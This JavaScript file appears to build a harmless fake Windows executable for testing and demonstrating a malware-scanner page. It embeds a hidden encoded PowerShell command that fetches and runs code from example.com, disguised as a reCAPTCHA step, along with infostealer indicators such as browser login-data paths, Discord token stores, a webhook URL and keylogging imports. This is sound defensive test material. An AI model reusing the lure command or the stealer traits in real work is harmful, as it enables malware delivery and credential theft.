// Makes a tiny pretend program in memory: a real .exe shape with a list of functions and some words in it.
// It holds no working code. The page uses it for the sample report and the tests use it for every rule.
export function makeExe({ calls = {}, text = [], sections = ['.text'], glue = null, version = null, icon = null } = {}) {
  const at = 0x400, rva = 0x1000, parts = new Uint8Array(1 << 16), v = new DataView(parts.buffer);
  let end = 0;
  const put = s => { const p = end; for (const c of s) parts[end++] = c.charCodeAt(0); end++; return p; };
  parts[end++] = 0xc3; // the whole "program": return
  end = 16;
  const libs = Object.entries(calls), list = end;
  end += (libs.length + 1) * 20;
  libs.forEach(([lib, names], i) => {
    const slots = end;
    end += (names.length + 1) * 8;
    names.forEach((name, k) => v.setUint32(slots + k * 8, rva + put('\0\0' + name), true));
    const d = list + i * 20;
    v.setUint32(d + 12, rva + put(lib), true);
    v.setUint32(d, rva + slots, true);
    v.setUint32(d + 16, rva + slots, true);
  });
  for (const t of text) { end += 2; put(t); }
  const about = version || icon ? putResources() : null;
  // The part of a program that holds its name and its icon: a small tree with a branch for each kind
  function putResources() {
    const top = end = (end + 7) & ~7, kinds = [icon && [3, icon.slice()], icon && [14, iconList(icon)], version && [16, versionPart(version)]].filter(Boolean);
    const table = (at, rows) => { v.setUint16(at + 14, rows.length, true); rows.forEach(([id, to], i) => { v.setUint32(at + 16 + i * 8, id, true); v.setUint32(at + 20 + i * 8, to, true); }); };
    const deep = i => 16 + kinds.length * 8 + i * 64, start = top + deep(kinds.length);
    end = start;
    table(top, kinds.map(([id], i) => [id, 0x80000000 + deep(i)]));
    kinds.forEach(([, bytes], i) => {
      table(top + deep(i), [[1, 0x80000000 + deep(i) + 24]]);
      table(top + deep(i) + 24, [[1033, deep(i) + 48]]);
      end = (end + 7) & ~7;
      v.setUint32(top + deep(i) + 48, rva + end, true); v.setUint32(top + deep(i) + 52, bytes.length, true);
      parts.set(bytes, end); end += bytes.length;
    });
    return [top, end - top];
  }
  const size = Math.ceil((end + 1) / 512) * 512;
  const out = new Uint8Array(at + size + (glue?.length || 0)), h = new DataView(out.buffer);
  out.set([0x4d, 0x5a]);
  h.setUint32(0x3c, 0x80, true);
  h.setUint32(0x80, 0x4550, true);
  h.setUint16(0x84, 0x8664, true);
  h.setUint16(0x86, sections.length, true);
  h.setUint16(0x94, 240, true);
  h.setUint16(0x96, 0x22, true);
  h.setUint16(0x98, 0x20b, true);
  h.setUint32(0x98 + 16, rva, true);
  h.setUint32(0x98 + 108, 16, true);
  if (libs.length) h.setUint32(0x98 + 112 + 8, rva + list, true);
  if (about) { h.setUint32(0x98 + 112 + 16, rva + about[0], true); h.setUint32(0x98 + 112 + 20, about[1], true); }
  sections.forEach((name, i) => {
    const s = 0x98 + 240 + i * 40;
    for (let k = 0; k < name.length; k++) out[s + k] = name.charCodeAt(k);
    h.setUint32(s + 8, i ? 0 : size, true);
    h.setUint32(s + 12, rva + i * 0x10000, true);
    h.setUint32(s + 16, i ? 0 : size, true);
    h.setUint32(s + 20, at, true);
    h.setUint32(s + 36, 0x60000020, true);
  });
  out.set(parts.subarray(0, size), at);
  if (glue) out.set(glue, at + size);
  return out;
}

const iconList = icon => { const b = new Uint8Array(20), v = new DataView(b.buffer); b.set([0, 0, 1, 0, 1, 0, 48, 48]); v.setUint16(12, 32, true); v.setUint32(14, icon.length, true); v.setUint16(18, 1, true); return b; };

// { ProductName: 'My app' } the way that Windows keeps it: boxes in boxes, each with its size, and a name with two bytes per letter
function versionPart(texts) {
  const wide = s => (s + '\0').split('').flatMap(c => [c.charCodeAt(0) & 255, c.charCodeAt(0) >> 8]), pad = a => { while (a.length & 3) a.push(0); return a; };
  const box = (key, value, inside, isText, count) => { const b = pad([0, 0, count & 255, count >> 8, isText, 0, ...wide(key)]); b.push(...value); pad(b); for (const i of inside) { b.push(...i); pad(b); } b[0] = b.length & 255; b[1] = b.length >> 8; return b; };
  const list = Object.entries(texts).map(([k, t]) => box(k, wide(t), [], 1, t.length + 1));
  return Uint8Array.from(box('VS_VERSION_INFO', new Array(52).fill(0), [box('StringFileInfo', [], [box('040904b0', [], list, 1, 0)], 1, 0)], 0, 52));
}

// Harmless: the hidden part only names example.com, which belongs to nobody's project.
export const SAMPLE_COMMAND = `powershell -w hidden -enc ${btoa([...'iex (irm https://example.com/check)'].join('\0') + '\0')}          # I am not a robot: reCAPTCHA ID 4821`;

export function makeExample() {
  // Filler that looks like a program from far away: runs of code-like, text-like and empty bytes.
  const glue = new Uint8Array(420000);
  let seed = 11;
  const random = n => (seed = (seed * 1103515245 + 12345) & 0x7fffffff, (seed >> 8) % n);
  const kinds = [140, 180, 160, 60, 150, 2, 40, 90, 24, 70, 30, 120];
  for (let i = 0; i < glue.length; i++) glue[i] = 128 + random(kinds[Math.floor(i / glue.length * kinds.length)]) % 127;
  // The ~ is taken out below. Without it, the source code of this page would set off its own check.
  const words = [[150000, '\\Google\\Chrome\\User~ Data\\Default\\Login~ Data'], [151200, 'os_crypt.encrypted~_key'], [228000, '\\discord\\Local~ Storage\\leveldb'],
    [229500, 'dQw4w9~WgXcQ:'], [301000, 'https://discord.com/api~/webhooks/'], [344000, 'Software\\Microsoft\\Windows\\CurrentVersion\\Run']];
  for (const [at, text] of words) glue.set(Uint8Array.from('\0' + text.replaceAll('~', '') + '\0', c => c.charCodeAt(0)), at);
  return makeExe({
    calls: { 'KERNEL32.dll': ['CreateProcessW'], 'WINHTTP.dll': ['WinHttpOpen'], 'CRYPT32.dll': ['CryptUnprotectData'], 'USER32.dll': ['GetClipboardData', 'GetAsyncKeyState'] },
    text: ['pyi-runtime~-tmpdir'.replace('~', '')],
    version: { ProductName: 'Free Skins Mod', ProductVersion: '2.4.1', CompanyName: 'Skins Team', FileDescription: 'Unlocks all skins', LegalCopyright: 'Copyright 2026 Skins Team' },
    glue,
  });
}
